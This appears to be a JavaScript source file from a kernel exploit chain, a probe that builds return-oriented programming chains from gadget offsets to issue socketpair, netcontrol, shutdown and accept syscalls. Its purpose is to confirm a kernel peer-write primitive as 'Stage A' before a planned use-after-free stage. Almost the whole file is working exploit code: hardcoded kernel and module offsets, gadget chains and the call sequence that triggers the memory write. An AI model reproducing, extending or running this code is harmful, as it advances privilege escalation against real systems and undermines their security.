// probe108 — deterministic peer-write oracle (Stage A, safe).
//
// netcontrol cmd 0x20000024 links two socketpair ends:
//   fd1 (sv[0]) -> S, fd2 (sv[1]) -> L ;  S+0x448=L, L+0x448=S, no refs kept.
//
// shutdown(S, SHUT_RDWR) enters 0x807139b0 -> 0x80b2d870 -> 0x80b2d7c0 on S:
//   rbx = [S+0x448] (= L),  then *(u16*)(L+0x76) = 0xa5.
// accept(L) reads its own +0x76 first (0x80739381) and returns it if nonzero
// (0x80739546 clears it). So accept(L) must return 165.
//
// The other direction: shutdown(L) writes S+0x76, accept(S) reads it.
// This validates the link, the peer write, and repeatability with no free,
// no callback and no race. Stage B (wide-window UAF) comes after.
const P108_IFINDEX = -1; // cmd 0x24 requires ifp == NULL

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00; // 135
  const NLC = b + 0x1d570; // 99
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  const sv = malloc(16);
  for (let i = 0; i < 16; i++) write8(sv + i, 0);
  write32(sv + 8, 0xffffffff); // delay = -1 -> no callout_reset

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: NLC, args: [P108_IFINDEX, 0x20000024, sv, 12], tag: 'link24' });

  const raw = (qwords, tag) => {
    const self = nextSlot();
    calls.push({ raw: qwords.concat([t.pop_rdi, self, t.store_rax]), tag });
  };

  const accept = (fdAddr, tag) => {
    raw(
      [
        t.pop_rax, 30,
        t.pop_rdi, fdAddr,
        MOV_EDI,
        t.pop_rsi, 0,
        t.pop_rdx, 0,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        t.syscall_wrapper,
      ],
      tag,
    );
  };

  const shutdown = (fdAddr, how, tag) => {
    raw(
      [
        t.pop_rax, 134,
        t.pop_rdi, fdAddr,
        MOV_EDI,
        t.pop_rsi, how,
        t.pop_rdx, 0,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        t.syscall_wrapper,
      ],
      tag,
    );
  };

  accept(sv + 4, 'acc0_base'); // baseline: +0x76 == 0
  shutdown(sv, 2, 'sh1'); // S -> L+0x76 = 0xa5
  accept(sv + 4, 'acc1');
  shutdown(sv, 2, 'sh2'); // repeat
  accept(sv + 4, 'acc2');
  shutdown(sv + 4, 2, 'sh3'); // L -> S+0x76 = 0xa5
  accept(sv, 'acc3');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [{ tag: 'sv', addr: sv, length: 16 }];
  return calls;
}
